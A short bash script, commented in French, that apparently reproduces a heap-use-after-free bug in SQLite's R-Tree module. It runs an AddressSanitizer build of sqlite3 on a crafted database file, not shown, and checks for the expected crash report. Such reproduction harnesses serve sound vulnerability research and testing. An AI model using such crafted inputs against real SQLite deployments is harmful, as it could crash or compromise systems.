#!/bin/bash
# Rejoue le PoC R-Tree UAF avec SQLite 3.53.0 compile sous ASan.
# Prérequis : sqlite3_ts_asan (THREADSAFE=1) ou sqlite3_asan (THREADSAFE=0) dans /tmp/rtree-trigger.
# Usage : ./run_asan.sh
HERE=$(cd "$(dirname "$0")" && pwd)
W=${WORK:-/tmp/rtree-trigger/poc}
mkdir -p "$W"
cd "$W"
cp -f "$HERE/o1.db" o1.db
rm -f o1_asan_out.db
ASAN_OPTIONS=detect_leaks=0 /tmp/rtree-trigger/sqlite3_ts_asan \
  "file:o1.db?mode=ro" "VACUUM main INTO 'o1_asan_out.db';"
echo "rc=$?   # 1 + rapport ASan heap-use-after-free attendu"
